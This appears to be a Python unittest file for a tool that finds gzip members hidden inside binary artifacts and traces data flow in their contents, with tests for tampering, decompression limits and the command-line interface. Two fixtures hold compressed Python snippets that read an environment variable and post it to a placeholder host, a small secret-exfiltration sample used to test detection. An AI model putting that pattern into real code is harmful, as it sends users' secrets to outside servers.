import gzip
import hashlib
import json
import os
import pathlib
import random
import subprocess
import sys
import tempfile
import unittest
import zlib

from pipeline import embedded_gzip as discovery

SCRIPT = pathlib.Path(__file__).resolve().parents[1] / "pipeline/embedded_gzip.py"


def compressed(data):
    return gzip.compress(data, mtime=0)


def digest(data):
    return hashlib.sha256(data).hexdigest()


class EmbeddedGzipTests(unittest.TestCase):
    def test_blinded_novel_and_benign_members_with_exact_spans(self):
        novel = (
            b'import os as x\nimport requests as y\n'
            b'a=x.getenv("unseen-fixture-field")\n'
            b'y.post("https://fixture.invalid", data=a)\n'
        )
        benign = b'comment = "os.getenv and requests.post are words, not calls"\n'
        first, second = compressed(benign), compressed(novel)
        prefix = random.Random(1892).randbytes(137)
        artifact = prefix + first + second + b"unknown-tail"
        report = discovery.inspect(artifact)
        self.assertEqual(report["status"], "complete_within_profile")
        self.assertEqual(report["input_sha256"], digest(artifact))
        left, right = report["members"]
        for member, offset, span, data in (
            (left, len(prefix), first, benign),
            (right, len(prefix) + len(first), second, novel),
        ):
            self.assertIsNone(member["parent_member"])
            self.assertEqual(member["parent_sha256"], digest(artifact))
            self.assertEqual(member["compressed"], {
                "offset": offset, "length": len(span), "sha256": digest(span),
            })
            self.assertEqual(member["expanded"], {"length": len(data), "sha256": digest(data)})
        self.assertEqual(left["source_flow"]["leads"], [])
        lead, = right["source_flow"]["leads"]
        span = lead["source"]
        self.assertEqual(novel[span["offset"]:span["offset"] + span["length"]],
                         b'x.getenv("unseen-fixture-field")')
        self.assertEqual(lead["relationship"], "syntactic_direct_definition_use")
        self.assertNotIn("unseen-fixture-field", json.dumps(report))
        self.assertNotIn("fixture.invalid", json.dumps(report))
        self.assertEqual(report, discovery.inspect(artifact))

    def test_nested_lineage_and_trailing_parent_sibling(self):
        inner = compressed(b"payload")
        outer_data = b"before" + inner + b"after"
        outer = compressed(outer_data)
        suffix = compressed(b"separate member")
        report = discovery.inspect(b"prefix" + outer + suffix)
        first, nested, sibling = report["members"]
        self.assertEqual(first["id"], 1)
        self.assertEqual(nested["parent_member"], first["id"])
        self.assertEqual(nested["parent_sha256"], digest(outer_data))
        self.assertEqual(nested["depth"], 2)
        self.assertEqual(nested["compressed"], {
            "offset": 6, "length": len(inner), "sha256": digest(inner),
        })
        self.assertEqual(sibling["compressed"]["offset"], 6 + len(outer))
        self.assertIsNone(sibling["parent_member"])

    def test_optional_header_fields_are_bounded_and_not_reported(self):
        original = compressed(b"plain text")
        header = bytearray(original[:10])
        header[3] = 2 | 4 | 8 | 16
        header.extend(b"\x03\x00abcfixture-name\0fixture-comment\0")
        header.extend((zlib.crc32(header) & 0xffff).to_bytes(2, "little"))
        member = bytes(header) + original[10:]
        result, = discovery.inspect(member)["members"]
        self.assertEqual(result["compressed"]["sha256"], digest(member))
        self.assertNotIn("fixture-name", json.dumps(result))
        tampered = bytearray(member)
        tampered[12] ^= 1
        self.assertEqual(discovery.inspect(bytes(tampered))["members"], [])
        too_long = bytes(original[:3]) + b"\x08" + original[4:10] + b"x" * 4096 + b"\0"
        report = discovery.inspect(too_long)
        self.assertEqual(report["limit_reason"], "header-bytes")
        self.assertEqual(report["members"], [])

    def test_tampered_truncated_and_false_magic_never_validate(self):
        member = compressed(b"random content")
        crc = bytearray(member)
        crc[-8] ^= 1
        size = bytearray(member)
        size[-1] ^= 1
        flags = bytearray(member)
        flags[3] |= 0x80
        for bad in (bytes(crc), bytes(size), bytes(flags), member[:-1], b"\x1f\x8b\x08"):
            with self.subTest(length=len(bad)):
                report = discovery.inspect(b"prefix" + bad)
                self.assertEqual(report["members"], [])
                self.assertEqual(sum(report["rejected"].values()), 1)
        for prefix_length in range(len(discovery.MAGIC), len(member)):
            self.assertEqual(discovery.inspect(member[:prefix_length])["members"], [])
        valid = compressed(b"valid sibling")
        report = discovery.inspect(bytes(crc) + b"noise" + valid)
        self.assertEqual(report["members"][0]["compressed"]["offset"], len(crc) + 5)

    def test_chunk_boundaries_and_exact_output_caps(self):
        # Incompressible bytes force multiple input and output chunks.
        data = random.Random(713).randbytes(discovery.CHUNK * 3 + 19)
        member = compressed(data)
        report = discovery.inspect(member + b"tail", discovery.Limits(member_bytes=len(data)))
        self.assertEqual(report["status"], "complete_within_profile")
        self.assertEqual(report["members"][0]["compressed"]["length"], len(member))
        self.assertEqual(report["members"][0]["expanded"]["sha256"], digest(data))
        # Highly compressed data exercises repeated unconsumed_tail.
        data = b"A" * (discovery.CHUNK * 3 + 3)
        report = discovery.inspect(compressed(data), discovery.Limits(member_bytes=len(data)))
        self.assertEqual(report["members"][0]["expanded"]["sha256"], digest(data))
        report = discovery.inspect(compressed(data), discovery.Limits(member_bytes=len(data) - 1))
        self.assertEqual(report["limit_reason"], "member-expanded-bytes")
        self.assertEqual(report["members"], [])
        self.assertEqual(report["attempted_expanded_bytes"], len(data))

    def test_global_budgets_and_depth(self):
        one = compressed(b"a" * 64)
        two = compressed(b"b" * 64)
        for limits, reason in (
            (discovery.Limits(expanded_bytes=100), "aggregate-expanded-bytes"),
            (discovery.Limits(offered_bytes=1), "offered-bytes"),
            (discovery.Limits(members=1), "members"),
            (discovery.Limits(probes=1), "probes"),
        ):
            report = discovery.inspect(one + two, limits)
            self.assertEqual(report["status"], "limit")
            self.assertEqual(report["limit_reason"], reason)
            self.assertLessEqual(len(report["members"]), 1)
        report = discovery.inspect(compressed(compressed(b"nested")), discovery.Limits(depth=1))
        self.assertEqual(report["limit_reason"], "depth")
        self.assertEqual(len(report["members"]), 1)
        report = discovery.inspect(one + two, discovery.Limits(analyses=1))
        self.assertTrue(report["source_analysis_limit_hit"])
        self.assertEqual(report["members"][1]["source_flow"]["status"], "analysis-limit")
        report = discovery.inspect(one, clock=iter((0.0, 10.0)).__next__)
        self.assertEqual(report["limit_reason"], "deadline")
        self.assertEqual(report["members"], [])

    def test_source_analysis_limits_preserve_valid_expansion_evidence(self):
        data = (
            b'import os\nimport requests\na=os.getenv("x")\n'
            b'requests.post("https://fixture.invalid", data=a)\n'
            b'requests.post("https://fixture.invalid", data=a)\n'
        )
        report = discovery.inspect(compressed(data), discovery.Limits(leads=1))
        self.assertEqual(report["members"][0]["expanded"]["sha256"], digest(data))
        self.assertEqual(report["members"][0]["source_flow"],
                         {"status": "analysis-limit", "leads": []})
        self.assertTrue(report["source_analysis_limit_hit"])
        report = discovery.inspect(compressed(b"x" * (discovery.source_flow.MAX_BYTES + 1)))
        self.assertEqual(report["members"][0]["source_flow"]["status"], "input-limit")
        self.assertTrue(report["source_analysis_limit_hit"])
        report = discovery.inspect(compressed(b""))
        self.assertEqual(report["members"][0]["expanded"], {"length": 0, "sha256": digest(b"")})

    def test_failed_members_consume_global_expansion_budget(self):
        # Force at least one successful inflate chunk before footer failure.
        broken = bytearray(compressed(b"z" * (discovery.CHUNK + 10)))
        broken[-8] ^= 1
        valid = compressed(b"v" * 100)
        report = discovery.inspect(bytes(broken) + valid,
                                   discovery.Limits(expanded_bytes=discovery.CHUNK + 50))
        self.assertEqual(report["limit_reason"], "aggregate-expanded-bytes")
        self.assertEqual(report["members"], [])
        self.assertGreaterEqual(report["attempted_expanded_bytes"], discovery.CHUNK)

    def test_cli_private_regular_file_and_explicit_limit(self):
        with tempfile.TemporaryDirectory() as directory:
            root = pathlib.Path(directory)
            path = root / "unrecognized-image"
            member = compressed(b"standalone text")
            path.write_bytes(b"prefix" + member)
            command = [sys.executable, "-B", str(SCRIPT), str(path)]
            output = subprocess.run(command, capture_output=True, timeout=10, check=True)
            self.assertEqual(json.loads(output.stdout)["members"][0]["compressed"]["offset"], 6)
            output = subprocess.run(command + ["--max-input-bytes", "1"],
                                    capture_output=True, timeout=10, check=False)
            self.assertEqual(output.returncode, 2)
            self.assertFalse(output.stdout)
            output = subprocess.run([sys.executable, "-B", str(SCRIPT), str(root)],
                                    capture_output=True, timeout=10, check=False)
            self.assertEqual(output.returncode, 2)
            self.assertFalse(output.stdout)
            if os.name == "posix":
                link = root / "link"
                link.symlink_to(path)
                output = subprocess.run([sys.executable, "-B", str(SCRIPT), str(link)],
                                        capture_output=True, timeout=10, check=False)
                self.assertEqual(output.returncode, 2)
                self.assertFalse(output.stdout)


if __name__ == "__main__":
    unittest.main()
